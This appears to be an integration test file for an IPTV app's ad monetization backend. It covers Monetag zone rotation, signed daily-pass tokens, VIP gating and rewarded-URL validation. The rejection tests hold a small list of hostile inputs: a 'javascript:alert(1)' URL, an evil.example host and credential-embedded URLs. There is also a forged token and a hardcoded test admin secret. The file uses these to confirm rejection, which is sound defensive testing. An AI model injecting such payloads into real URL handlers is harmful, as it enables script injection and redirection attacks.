  assert.equal(/mitgo|admitad|adsterra|rzekl|highperformanceformat|pemsrv|realsrv/i.test(securitySource), false);
  const { buildContentSecurityPolicy } = await import('../server/security.js');
  const cspHeader = buildContentSecurityPolicy();
  assert.match(cspHeader, /script-src[^;]*https:\/\/\*\.uplcm\.com/);
  assert.match(cspHeader, /connect-src[^;]*https:\/\/\*\.uplcm\.com/);
  assert.match(cspHeader, /frame-src[^;]*https:\/\/\*\.uplcm\.com/);

  // 2. Verify live mode config & rejection of testMode=true toggle
  const rejectRes = await fetch(`${baseUrl}/api/admin/ads/config`, {
    method: 'PUT',
    headers: { 'Content-Type': 'application/json', 'x-admin-token': 'test-admin-secret-123' },
    body: JSON.stringify({ testMode: true }),
  });
  assert.equal(rejectRes.status, 400);

  const liveCfgRes = await fetch(`${baseUrl}/api/ads/config`);
  assert.equal(liveCfgRes.status, 200);
  const liveCfg = (await liveCfgRes.json()) as any;
  assert.equal(liveCfg.data.testMode, false);
  assert.equal(liveCfg.data.monetag.showRegularAds, true);
  assert.equal(liveCfg.data.formats.banner, true);
  assert.equal(liveCfg.data.formats.sticky, true);
  assert.equal(liveCfg.data.formats.interstitial, true);
  assert.equal(liveCfg.data.monetag.zones.length, 10);
  for (const z of liveCfg.data.monetag.zones) {
    assert.ok(z.url.startsWith('https://uplcm.com/4/'), `Expected stored Monetag URL, got ${z.url}`);
  }

  // 3. Verify Monetag smartlinks rotate cleanly and 4-tier suppression blocks sticky/extra formats across all tiers
  const sharedLs = new Map<string, string>();
  const runTierRender = async (adState: 'free' | 'vip', tierName?: 'none' | 'daily' | 'vip' | 'reward') => {
    const appended: any[] = [];
    const makeNode = (tag: string): any => ({
      tagName: tag.toUpperCase(),
      id: '',
      className: '',
      style: {},
      textContent: '',
      children: [] as any[],
      attributes: {} as Record<string, string>,
      parentNode: { removeChild: () => {} },
      setAttribute(k: string, v: string) { this.attributes[k] = String(v); },
      getAttribute(k: string) { return this.attributes[k] || null; },
      appendChild(child: any) { this.children.push(child); return child; },
      addEventListener: () => {},
      querySelector: () => null,
    });
    const liveStaticCfg = JSON.parse(JSON.stringify(cfgSandbox.MRS_ADS_CONFIG));
    const mrsAdsObj: any = { state: () => adState, _trackLoadedScript: () => {} };
    if (tierName) {
      mrsAdsObj.tier = () => tierName;
    }
    const sb: any = {
      console, Date, Math, JSON, Promise, Error, parseInt, URL, Blob,
      setTimeout: () => 1, clearTimeout: () => {}, setInterval: () => 2, clearInterval: () => {},
      CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
      addEventListener: () => {},
      dispatchEvent: () => true,
      MRS_AD_STATE: adState,
      MRS_ADS: mrsAdsObj,
      MRS_ADS_CONFIG: liveStaticCfg,
      navigator: { language: 'en-US', userAgent: 'Mozilla/5.0' },
      location: { pathname: '/', hash: '' },
      innerWidth: 390,
      localStorage: {
        getItem: (k: string) => (sharedLs.has(k) ? sharedLs.get(k)! : null),
        setItem: (k: string, v: string) => { sharedLs.set(String(k), String(v)); },
        removeItem: (k: string) => { sharedLs.delete(String(k)); },
      },
      sessionStorage: { getItem: () => null, setItem: () => {} },
      document: {
        readyState: 'complete',
        documentElement: { getAttribute: () => null },
        body: { appendChild: (el: any) => appended.push(el) },
        querySelector: () => null,
        querySelectorAll: () => [],
        getElementById: () => null,
        createElement: (tag: string) => makeNode(tag),
        addEventListener: () => {},
      },
      fetch: async () => ({
        ok: true,
        status: 200,
        json: async () => liveCfg,
      }),
    };
    sb.window = sb;
    vm.runInNewContext(adManagerSource, sb, { filename: 'ad-manager.js' });
    await new Promise((r) => setTimeout(r, 20));
    return {
      sticky: appended.find((el) => el.id === 'mrs-sticky-mobile-ad') || null,
      pickedZone: sb.MRS_ADS_PICK_BANNER_ZONE ? sb.MRS_ADS_PICK_BANNER_ZONE() : null,
    };
  };

  // Sticky & extra formats suppressed across real 4-tier runtime ('none', 'daily', 'vip', 'reward')
  for (const [st, t] of [
    ['free', 'none'],
    ['free', 'daily'],
    ['vip', 'vip'],
    ['vip', 'reward'],
  ] as const) {
    const res = await runTierRender(st, t);
    assert.equal(res.sticky, null, `Tier '${t}' must suppress sticky/extra Monetag formats`);
  }

  // Rotation still cycles cleanly through all Monetag direct zones for home-top static banner selection
  sharedLs.clear();
  const r1 = await runTierRender('free', 'daily');
  const r2 = await runTierRender('free', 'daily');
  assert.equal(r1.pickedZone?.url, 'https://uplcm.com/4/11226634');
  assert.equal(r2.pickedZone?.url, 'https://uplcm.com/4/11683565');
});

test('36. Daily Free TV Gate 1 ad/day flow enforces watch duration, issues signed daily token, and persists pass status', async () => {
  const dailyDevice = 'daily_dev_one_001';

  const statusBeforeRes = await fetch(`${baseUrl}/api/daily/status?deviceId=${encodeURIComponent(dailyDevice)}`);
  assert.equal(statusBeforeRes.status, 200);
  const statusBefore = (await statusBeforeRes.json()) as any;
  assert.equal(statusBefore.ok, true);
  assert.equal(statusBefore.adsDone, 0);
  assert.equal(statusBefore.adsRequired, 1);
  assert.equal(statusBefore.tier, 'none');

  const startRes = await fetch(`${baseUrl}/api/daily/start`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ deviceId: dailyDevice, trigger: 'first_play' }),
  });
  assert.equal(startRes.status, 200);
  const startJson = (await startRes.json()) as any;
  assert.equal(startJson.ok, true);
  assert.ok(startJson.nonce);
  assert.equal(startJson.data.testMode, false);

  // Too early completion must fail with 400 too_early
  const earlyRes = await fetch(`${baseUrl}/api/daily/complete`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ deviceId: dailyDevice, nonce: startJson.nonce }),
  });
  assert.equal(earlyRes.status, 400);
  const earlyJson = (await earlyRes.json()) as any;
  assert.equal(earlyJson.error.code, 'too_early');

  // Backdate created_at beyond minWatchMs to verify legitimate completion
  run('UPDATE daily_ad_sessions SET created_at = ? WHERE nonce = ?', Date.now() - 25_000, startJson.nonce);

  const completeRes = await fetch(`${baseUrl}/api/daily/complete`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ deviceId: dailyDevice, nonce: startJson.nonce }),
  });
  assert.equal(completeRes.status, 200);
  const completeJson = (await completeRes.json()) as any;
  assert.equal(completeJson.ok, true);
  assert.ok(completeJson.passToken);
  assert.equal(completeJson.adsDone, 1);
  assert.equal(completeJson.adsRequired, 1);
  assert.equal(completeJson.tier, 'daily');

  // Sending x-daily-token resolves tier: 'daily'
  const statusAfterRes = await fetch(`${baseUrl}/api/daily/status?deviceId=${encodeURIComponent(dailyDevice)}`, {
    headers: { 'x-daily-token': completeJson.passToken },
  });
  assert.equal(statusAfterRes.status, 200);
  const statusAfter = (await statusAfterRes.json()) as any;
  assert.equal(statusAfter.tier, 'daily');
  assert.equal(statusAfter.adsDone, 1);
  assert.equal(statusAfter.nextGateAt, null);

  // Starting another daily ad when already unlocked returns 409 already_unlocked
  const repeatStartRes = await fetch(`${baseUrl}/api/daily/start`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ deviceId: dailyDevice, trigger: 'channel_switch' }),
  });
  assert.equal(repeatStartRes.status, 409);
  const repeatStartJson = (await repeatStartRes.json()) as any;
  assert.equal(repeatStartJson.error.code, 'already_unlocked');
});

test('37. Configurable REQUIRED_ADS_PER_DAY=2 enforces second-ad cooldown against channel_switch while allowing fresh app_open', async () => {
  const devTwo = 'daily_dev_two_002';

  const setTwoRes = await fetch(`${baseUrl}/api/admin/ads/config`, {
    method: 'PUT',
    headers: { 'Content-Type': 'application/json', 'x-admin-token': 'test-admin-secret-123' },
    body: JSON.stringify({
      daily: { requiredAdsPerDay: 2, secondAdMinViewMinutes: 30 },
    }),
  });
  assert.equal(setTwoRes.status, 200);

  // Ad #1
  const s1Res = await fetch(`${baseUrl}/api/daily/start`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ deviceId: devTwo, trigger: 'first_play' }),
  });
  assert.equal(s1Res.status, 200);
  const s1 = (await s1Res.json()) as any;
  run('UPDATE daily_ad_sessions SET created_at = ? WHERE nonce = ?', Date.now() - 25_000, s1.nonce);

  const c1Res = await fetch(`${baseUrl}/api/daily/complete`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ deviceId: devTwo, nonce: s1.nonce }),
  });
  assert.equal(c1Res.status, 200);
  const c1 = (await c1Res.json()) as any;
  assert.equal(c1.adsDone, 1);
  assert.equal(c1.adsRequired, 2);
  assert.ok(c1.nextGateAt);

  // Immediate channel_switch trigger must be blocked (never back-to-back)
  const backToBackRes = await fetch(`${baseUrl}/api/daily/start`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ deviceId: devTwo, trigger: 'channel_switch' }),
  });
  assert.equal(backToBackRes.status, 429);
  const backToBackJson = (await backToBackRes.json()) as any;
  assert.equal(backToBackJson.error.code, 'second_ad_cooldown');

  // Fresh app_open trigger is allowed cleanly and completes Ad #2
  const s2Res = await fetch(`${baseUrl}/api/daily/start`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ deviceId: devTwo, trigger: 'app_open' }),
  });
  assert.equal(s2Res.status, 200);
  const s2 = (await s2Res.json()) as any;
  assert.equal(s2.data.adNumber, 2);
  run('UPDATE daily_ad_sessions SET created_at = ? WHERE nonce = ?', Date.now() - 25_000, s2.nonce);

  const c2Res = await fetch(`${baseUrl}/api/daily/complete`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ deviceId: devTwo, nonce: s2.nonce }),
  });
  assert.equal(c2Res.status, 200);
  const c2 = (await c2Res.json()) as any;
  assert.equal(c2.adsDone, 2);
  assert.equal(c2.adsRequired, 2);
  assert.equal(c2.nextGateAt, null);

  // Restore requiredAdsPerDay back to 1
  const restoreOneRes = await fetch(`${baseUrl}/api/admin/ads/config`, {
    method: 'PUT',
    headers: { 'Content-Type': 'application/json', 'x-admin-token': 'test-admin-secret-123' },
    body: JSON.stringify({ daily: { requiredAdsPerDay: 1 } }),
  });
  assert.equal(restoreOneRes.status, 200);
});

test('38. /api/daily/fail-allow, funnel telemetry report, VIP gate bypass, and 1h reward-to-daily credit all enforce policy', async () => {
  const failDev = 'daily_fail_dev_003';

  // 1. First fail-allow succeeds once per 7 days
  const fail1Res = await fetch(`${baseUrl}/api/daily/fail-allow`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ deviceId: failDev, reason: 'adblock_detected' }),
  });
  assert.equal(fail1Res.status, 200);
  const fail1 = (await fail1Res.json()) as any;
  assert.equal(fail1.ok, true);
  assert.equal(fail1.tier, 'daily');
  assert.ok(fail1.passToken);

  // Second fail-allow inside 7 days is rejected
  const fail2Res = await fetch(`${baseUrl}/api/daily/fail-allow`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ deviceId: failDev, reason: 'adblock_detected' }),
  });
  assert.equal(fail2Res.status, 403);
  const fail2 = (await fail2Res.json()) as any;
  assert.equal(fail2.error.code, 'fail_allow_exhausted');

  // 2. Funnel telemetry collects free user events & exposes metrics in /api/admin/ads/report
  const funnelRes = await fetch(`${baseUrl}/api/ads/funnel`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      deviceId: 'funnel_dev_004',
      events: [
        { event: 'gate_shown', tier: 'none', channelId: 'ch-1' },
        { event: 'ad_started', tier: 'none', channelId: 'ch-1' },
        { event: 'ad_completed', tier: 'daily', channelId: 'ch-1' },
      ],
    }),
  });
  assert.equal(funnelRes.status, 200);
  const funnelJson = (await funnelRes.json()) as any;
  assert.equal(funnelJson.data.accepted, 3);

  const reportRes = await fetch(`${baseUrl}/api/admin/ads/report?days=7`, {
    headers: { 'x-admin-token': 'test-admin-secret-123' },
  });
  assert.equal(reportRes.status, 200);
  const reportJson = (await reportRes.json()) as any;
  assert.ok(reportJson.data.funnel.gateShown >= 1);
  assert.ok(reportJson.data.funnel.adCompleted >= 1);
  assert.ok(reportJson.data.daily.passesToday >= 1);
  assert.ok(reportJson.data.daily.failGrantsToday >= 1);

  // 3. Paid VIP Bearer is rejected from /api/daily/start with 409 already_vip (zero ads)
  const vipStartRes = await fetch(`${baseUrl}/api/daily/start`, {
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      Authorization: `Bearer ${activeVipToken}`,
      'x-device-id': TEST_DEVICE,
    },
    body: JSON.stringify({ deviceId: TEST_DEVICE, trigger: 'first_play' }),
  });
  assert.equal(vipStartRes.status, 409);
  const vipStartJson = (await vipStartRes.json()) as any;
  assert.equal(vipStartJson.error.code, 'already_vip');

  // 4. 1-hour Reward VIP in Live Run Mode grants VIP token AND credits today's daily pass
  await fetch(`${baseUrl}/admin/rewards/toggle`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'x-admin-token': 'test-admin-secret-123' },
    body: JSON.stringify({ network: 'monetag', enabled: true, showFn: 'show_11226634' }),
  });
  try {
    const rewardDev = 'reward_daily_credit_005';
    const rStartRes = await fetch(`${baseUrl}/api/rewards/start`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ deviceId: rewardDev, network: 'monetag' }),
    });
    assert.equal(rStartRes.status, 200);
    const rStart = (await rStartRes.json()) as any;
    run(
      'UPDATE reward_sessions SET created_at = ? WHERE nonce = ?',
      new Date(Date.now() - 25_000).toISOString(),
      rStart.data.nonce
    );

    const rClaimRes = await fetch(`${baseUrl}/api/rewards/claim`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ deviceId: rewardDev, nonce: rStart.data.nonce, network: 'monetag' }),
    });
    assert.equal(rClaimRes.status, 200);
    const rClaim = (await rClaimRes.json()) as any;
    assert.equal(rClaim.ok, true);
    assert.equal(rClaim.data.tier, 'reward');
    assert.ok(rClaim.data.token);
    assert.ok(rClaim.data.dailyToken);
    assert.ok(rClaim.data.dailyExpiresAt);
    assert.ok(rClaim.data.dailyDay);
    assert.equal(rClaim.data.dailyAdsRequired, 1);

    // Valid x-daily-token resolves 'daily' for rewardDev, while forged or cross-device tokens fall back to 'none'
    const validDailyStatusRes = await fetch(`${baseUrl}/api/daily/status?deviceId=${encodeURIComponent(rewardDev)}`, {
      headers: { 'x-daily-token': rClaim.data.dailyToken },
    });
    assert.equal(validDailyStatusRes.status, 200);
    const validDailyStatus = (await validDailyStatusRes.json()) as any;
    assert.equal(validDailyStatus.tier, 'daily');
    assert.equal(validDailyStatus.adsDone, 1);

    const crossDeviceStatusRes = await fetch(`${baseUrl}/api/daily/status?deviceId=other_device_9999`, {
      headers: { 'x-daily-token': rClaim.data.dailyToken },
    });
    assert.equal(crossDeviceStatusRes.status, 200);
    const crossDeviceStatus = (await crossDeviceStatusRes.json()) as any;
    assert.equal(crossDeviceStatus.tier, 'none');
    assert.equal(crossDeviceStatus.adsDone, 0);

    const forgedDailyStatusRes = await fetch(`${baseUrl}/api/daily/status?deviceId=${encodeURIComponent(rewardDev)}`, {
      headers: { 'x-daily-token': `${rClaim.data.dailyToken.slice(0, -4)}AAAA` },
    });
    assert.equal(forgedDailyStatusRes.status, 200);
    const forgedDailyStatus = (await forgedDailyStatusRes.json()) as any;
    assert.equal(forgedDailyStatus.tier, 'none');

    // Decoded daily token includes day + dayEndAt, and expired daily tokens are rejected (410 expired)
    const { verifyToken, issueDailyPassToken, checkEntitlement } = await import('../server/mrs-iptv-backend/src/redeem.js');
    const decodedDaily = verifyToken(rClaim.data.dailyToken);
    assert.ok(decodedDaily);
    assert.equal(decodedDaily.day, rClaim.data.dailyDay);
    assert.equal(decodedDaily.dayEndAt, rClaim.data.dailyExpiresAt);

    const expiredDailyToken = issueDailyPassToken({
      deviceId: rewardDev,
      day: rClaim.data.dailyDay,
      adsDone: 1,
      adsRequired: 1,
      expiresAtMs: Date.now() - 60_000,
    });
    const expiredCheck = checkEntitlement({ token: expiredDailyToken, deviceId: rewardDev });
    assert.equal(expiredCheck.ok, false);
    assert.equal(expiredCheck.status, 410);
    assert.equal(expiredCheck.code, 'expired');

    const { signToken, hashDevice } = await import('../server/mrs-iptv-backend/src/redeem.js');
    const badDayEndToken = signToken({
      v: 1,
      kind: 'daily',
      dev: hashDevice(rewardDev),
      day: rClaim.data.dailyDay,
      dayEndAt: 'not-a-valid-iso-date',
      adsDone: 1,
      req: 1,
      exp: Math.floor((Date.now() + 3600_000) / 1000),
    });
    const badDayEndCheck = checkEntitlement({ token: badDayEndToken, deviceId: rewardDev });
    assert.equal(badDayEndCheck.ok, false);
    assert.equal(badDayEndCheck.status, 401);

    const crossDeviceCheck = checkEntitlement({ token: rClaim.data.dailyToken, deviceId: 'other_device_9999' });
    assert.equal(crossDeviceCheck.ok, false);
    assert.equal(crossDeviceCheck.status, 401);
  } finally {
    await fetch(`${baseUrl}/admin/rewards/toggle`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'x-admin-token': 'test-admin-secret-123' },
      body: JSON.stringify({ network: 'monetag', enabled: false, showFn: null }),
    });
  }
});

test('30. Monetag rewarded.url configuration validates approved HTTPS URLs, propagates via /api/ads/config + /api/rewards/start, and drives dynamic ad triggers', async () => {
  const adminHeaders = {
    'Content-Type': 'application/json',
    'x-admin-token': 'test-admin-secret-123',
  };

  // Reject unsafe or non-Monetag rewarded URLs across both PUT /api/admin/ads/config and POST /api/admin/rewards/toggle
  const invalidUrls = [
    'javascript:alert(1)',
    'http://uplcm.com/4/9912130',
    'https://evil.example/4/9912130',
    'https://user:pass@uplcm.com/4/9912130',
    'https://uplcm.com:8443/4/9912130',
  ];
  for (const badUrl of invalidUrls) {
    const putBad = await fetch(`${baseUrl}/api/admin/ads/config`, {
      method: 'PUT',
      headers: adminHeaders,
      body: JSON.stringify({ monetag: { rewarded: { enabled: true, url: badUrl } } }),
    });
    assert.equal(putBad.status, 400, `PUT should reject ${badUrl}`);
    const putBadJson = (await putBad.json()) as any;
    assert.equal(putBadJson.error?.code, 'invalid_rewarded_url');

    const toggleBad = await fetch(`${baseUrl}/api/admin/rewards/toggle`, {
      method: 'POST',
      headers: adminHeaders,
      body: JSON.stringify({ network: 'monetag', rewardedUrl: badUrl }),
    });
    assert.equal(toggleBad.status, 400, `Toggle should reject ${badUrl}`);
    const toggleBadJson = (await toggleBad.json()) as any;
    assert.equal(toggleBadJson.error?.code, 'invalid_rewarded_url');
  }

  // Reject mismatched url and rewardedUrl on toggle
  const mismatchRes = await fetch(`${baseUrl}/api/admin/rewards/toggle`, {
    method: 'POST',
    headers: adminHeaders,
    body: JSON.stringify({
      network: 'monetag',
      url: 'https://uplcm.com/4/9912130',
      rewardedUrl: 'https://uplcm.com/4/11226634',
    }),
  });
  assert.equal(mismatchRes.status, 400);
  const mismatchJson = (await mismatchRes.json()) as any;
  assert.equal(mismatchJson.error?.code, 'invalid_rewarded_url');

  try {
    // Configure live mode with ONLY monetag.rewarded.url (no showFn, no custom zoneId)
    const saveRes = await fetch(`${baseUrl}/api/admin/ads/config`, {
      method: 'PUT',
      headers: adminHeaders,
      body: JSON.stringify({
        testMode: false,
        monetag: {
          rewarded: {
            enabled: true,
            showFn: null,
            zoneId: null,
            url: 'https://uplcm.com/4/9912130',
          },
        },
      }),
    });
    assert.equal(saveRes.status, 200);
    const saveJson = (await saveRes.json()) as any;
    assert.equal(saveJson.data.monetag.rewarded.url, 'https://uplcm.com/4/9912130');

    const pubCfgRes = await fetch(`${baseUrl}/api/ads/config`);
    assert.equal(pubCfgRes.status, 200);
    const pubCfgJson = (await pubCfgRes.json()) as any;
    assert.equal(pubCfgJson.data.monetag.rewardedEnabled, true);
    assert.equal(pubCfgJson.data.monetag.rewardedUrl, 'https://uplcm.com/4/9912130');
    assert.equal(pubCfgJson.data.rewards.anyRewardedAvailable, true);

    const startRes = await fetch(`${baseUrl}/api/rewards/start`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ deviceId: 'reward-url-device-12345', network: 'monetag' }),
    });
    assert.equal(startRes.status, 200);
    const startJson = (await startRes.json()) as any;
    assert.equal(startJson.data.rewardUrl, 'https://uplcm.com/4/9912130');

    // Also confirm toggle updates monetag.rewarded.url and clears with null
    const toggleOk = await fetch(`${baseUrl}/api/admin/rewards/toggle`, {
      method: 'POST',
      headers: adminHeaders,
      body: JSON.stringify({ network: 'monetag', rewardedUrl: 'https://monetag.com/rewarded/line1' }),
    });
    assert.equal(toggleOk.status, 200);
    const toggleOkJson = (await toggleOk.json()) as any;
    assert.equal(toggleOkJson.data.monetag.rewarded.url, 'https://monetag.com/rewarded/line1');

    // Verify rewardAds.js recognizes dynamic URL-based trigger when enabled + url is set (even without server rewardedEnabled)
    const openedUrls: string[] = [];
    const createdEls: Record<string, any> = {};
    let intervalCb: any = null;
    const makeEl = (tag: string, id = '') => {
      const el: any = { tagName: tag.toUpperCase(), id, style: {}, textContent: '', _innerHTML: '', parentNode: { removeChild: () => {} }, setAttribute: () => {}, onclick: null };
      Object.defineProperty(el, 'innerHTML', {
        get: () => el._innerHTML,
        set: (val: string) => {
          el._innerHTML = val;
          if (val.includes('mrs-reward-cancel')) createdEls['mrs-reward-cancel'] = { onclick: null };
          if (val.includes('mrs-reward-timer')) createdEls['mrs-reward-timer'] = { textContent: '' };
          if (val.includes('mrs-reward-open-link')) {
            const linkEl: any = { attrs: {}, onclick: null, setAttribute: (k: string, v: string) => { linkEl.attrs[k] = v; } };
            createdEls['mrs-reward-open-link'] = linkEl;
          }
        },
      });
      if (id) createdEls[id] = el;
      return el;
    };
    const urlSandbox: any = {
      console, Date, Math, JSON, Promise, Error, parseInt, URL,
      setTimeout: () => 1, clearTimeout: () => {},
      setInterval: (fn: any) => { intervalCb = fn; return 2; }, clearInterval: () => {},
      open: (u: string) => { openedUrls.push(String(u)); return { closed: false }; },
      CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
      addEventListener: () => {}, dispatchEvent: () => true,
      MRS_AD_STATE: 'free',
      MRS_ADS_CONFIG: {
        apiBaseUrl: '',
        testMode: false,
        monetag: { rewarded: { enabled: true, snippet: null, showFn: null, url: 'https://uplcm.com/4/9912130' } },
      },
      __MRS_ADS_SERVER_CONFIG: { testMode: false, monetag: { rewardedEnabled: false, rewardedUrl: 'https://uplcm.com/4/9912130' }, rewards: { cooldownMinutes: 180 } },
      MRS_ADS: { state: () => urlSandbox.MRS_AD_STATE, enterVipMode: () => { urlSandbox.MRS_AD_STATE = 'vip'; }, refresh: async () => 'vip' },
      localStorage: { getItem: () => null, setItem: () => {}, removeItem: () => {} },
      document: {
        readyState: 'complete',
        body: { appendChild: (el: any) => { if (el.id) createdEls[el.id] = el; } },
        createElement: (tag: string) => makeEl(tag),
        getElementById: (id: string) => createdEls[id] || null,
        addEventListener: () => {},
      },
      fetch: async (u: string) => {
        if (u.includes('/api/rewards/start')) {
          return { ok: true, status: 200, json: async () => ({ ok: true, data: { nonce: 'b'.repeat(48), network: 'monetag', minWatchMs: 2000 } }) };
        }
        if (u.includes('/api/rewards/claim')) {
          return { ok: true, status: 200, json: async () => ({ ok: true, data: { token: 'signed-url-reward', plan: 'reward1h', expiresAt: new Date(Date.now() + 3600_000).toISOString() } }) };
        }
        return { ok: false, status: 404, json: async () => ({ ok: false }) };
      },
    };
    urlSandbox.window = urlSandbox;
    vm.runInNewContext(rewardAdsSource, urlSandbox, { filename: 'rewardAds.js' });
    assert.equal(urlSandbox.MRS_REWARD_ADS.isAvailable().available, true);
    const p = urlSandbox.MRS_REWARD_ADS.startAndWatch('monetag');
    await new Promise((r) => setTimeout(r, 20));
    assert.equal(openedUrls[0], 'https://uplcm.com/4/9912130');
    assert.equal(createdEls['mrs-reward-open-link']?.attrs?.href, 'https://uplcm.com/4/9912130');
    intervalCb();
    intervalCb();
    const resEnt = await p;
    assert.equal(resEnt.plan, 'reward1h');
  } finally {
    await fetch(`${baseUrl}/api/admin/ads/config`, {
      method: 'PUT',
      headers: adminHeaders,
      body: JSON.stringify({
        testMode: true,
        monetag: { rewarded: { enabled: false, showFn: null, zoneId: null, url: null } },
      }),
    });
  }
});

test('39. Server-configured rewardedUrl and rewardedZoneId enforce strict URL/ID validation, ad gate eligibility, and stale cache clearing', async () => {
  const { getAdRuntimeConfig } = await import('../src/lib/useAdGate.js');
  const { fetchDynamicAdConfig } = await import('../src/lib/adSystem.js');
  const origWindow = (globalThis as any).window;
  const origDocument = (globalThis as any).document;
  const origFetch = (globalThis as any).fetch;

  try {
    // 1. rewardAds.js rejects unsafe serverCfg.monetag.rewardedUrl when no valid fallback is enabled
    for (const unsafeUrl of ['javascript:alert(1)', 'https://evil.example/4/9912130', 'http://uplcm.com/4/9912130']) {
      const unsafeSb: any = {
        console, Date, Math, JSON, Promise, Error, parseInt, URL,
        setTimeout: () => 1, clearTimeout: () => {}, setInterval: () => 2, clearInterval: () => {},
        CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
        addEventListener: () => {}, dispatchEvent: () => true,
        MRS_AD_STATE: 'free',
        MRS_ADS_CONFIG: { apiBaseUrl: '', testMode: false, monetag: { rewarded: { enabled: false, snippet: null, showFn: null, zoneId: null, url: null } } },
        __MRS_ADS_SERVER_CONFIG: { testMode: false, monetag: { rewardedEnabled: false, rewardedUrl: unsafeUrl, rewardedZoneId: null }, rewards: { cooldownMinutes: 180 } },
        MRS_ADS: { state: () => 'free', enterVipMode: () => {}, refresh: async () => 'free' },
        localStorage: { getItem: () => null, setItem: () => {}, removeItem: () => {} },
        document: { readyState: 'complete', body: { appendChild: () => {} }, createElement: () => ({ style: {}, setAttribute: () => {}, innerHTML: '' }), getElementById: () => null, addEventListener: () => {} },
        fetch: async () => ({ ok: false, status: 404, json: async () => ({}) }),
      };
      unsafeSb.window = unsafeSb;
      vm.runInNewContext(rewardAdsSource, unsafeSb, { filename: 'rewardAds.js' });
      assert.equal(unsafeSb.MRS_REWARD_ADS.isAvailable().available, false, `Should reject unsafe server URL ${unsafeUrl}`);
    }

    // 2. rewardAds.js enables and launches Monetag zone directly when server configures rewardedZoneId alone
    const openedUrls: string[] = [];
    const createdEls: Record<string, any> = {};
    let intervalCb: any = null;
    const makeEl = (tag: string, id = '') => {
      const el: any = { tagName: tag.toUpperCase(), id, style: {}, textContent: '', _innerHTML: '', parentNode: { removeChild: () => {} }, setAttribute: () => {}, onclick: null };
      Object.defineProperty(el, 'innerHTML', {
        get: () => el._innerHTML,
        set: (val: string) => {
          el._innerHTML = val;
          if (val.includes('mrs-reward-cancel')) createdEls['mrs-reward-cancel'] = { onclick: null };
          if (val.includes('mrs-reward-timer')) createdEls['mrs-reward-timer'] = { textContent: '' };
          if (val.includes('mrs-reward-open-link')) {
            const linkEl: any = { attrs: {}, onclick: null, setAttribute: (k: string, v: string) => { linkEl.attrs[k] = v; } };
            createdEls['mrs-reward-open-link'] = linkEl;
          }
        },
      });
      if (id) createdEls[id] = el;
      return el;
    };
    const zoneOnlySb: any = {
      console, Date, Math, JSON, Promise, Error, parseInt, URL,
      setTimeout: () => 1, clearTimeout: () => {},
      setInterval: (fn: any) => { intervalCb = fn; return 2; }, clearInterval: () => {},
      open: (u: string) => { openedUrls.push(String(u)); return { closed: false }; },
      CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
      addEventListener: () => {}, dispatchEvent: () => true,
      MRS_AD_STATE: 'free',
      MRS_ADS_CONFIG: { apiBaseUrl: '', testMode: false, monetag: { rewarded: { enabled: false, snippet: null, showFn: null, zoneId: null, url: null } } },
      __MRS_ADS_SERVER_CONFIG: { testMode: false, monetag: { rewardedEnabled: false, rewardedZoneId: '11683565', rewardedUrl: null }, rewards: { cooldownMinutes: 180 } },
      MRS_ADS: { state: () => zoneOnlySb.MRS_AD_STATE, enterVipMode: () => { zoneOnlySb.MRS_AD_STATE = 'vip'; }, refresh: async () => 'vip' },
      localStorage: { getItem: () => null, setItem: () => {}, removeItem: () => {} },
      document: {
        readyState: 'complete',
        body: { appendChild: (el: any) => { if (el.id) createdEls[el.id] = el; } },
        createElement: (tag: string) => makeEl(tag),
        getElementById: (id: string) => createdEls[id] || null,
        addEventListener: () => {},
      },
      fetch: async (u: string) => {
        if (u.includes('/api/rewards/start')) {
          return { ok: true, status: 200, json: async () => ({ ok: true, data: { nonce: 'c'.repeat(48), network: 'monetag', minWatchMs: 2000 } }) };
        }
        if (u.includes('/api/rewards/claim')) {
          return { ok: true, status: 200, json: async () => ({ ok: true, data: { token: 'signed-zone-reward', plan: 'reward1h', expiresAt: new Date(Date.now() + 3600_000).toISOString() } }) };
        }
        return { ok: false, status: 404, json: async () => ({ ok: false }) };
      },
    };
    zoneOnlySb.window = zoneOnlySb;
    vm.runInNewContext(rewardAdsSource, zoneOnlySb, { filename: 'rewardAds.js' });
    assert.equal(zoneOnlySb.MRS_REWARD_ADS.isAvailable().available, true);
    const p = zoneOnlySb.MRS_REWARD_ADS.startAndWatch('monetag');
    await new Promise((r) => setTimeout(r, 20));
    assert.equal(openedUrls[0], 'https://uplcm.com/4/11683565');
    assert.equal(createdEls['mrs-reward-open-link']?.attrs?.href, 'https://uplcm.com/4/11683565');
    intervalCb();
    intervalCb();
    const ent = await p;
    assert.equal(ent.plan, 'reward1h');

    // 3. useAdGate getAdRuntimeConfig validates rewardedUrl/rewardedZoneId and reflects server eligibility
    (globalThis as any).window = {
      __MRS_ADS_SERVER_CONFIG: {
        testMode: false,
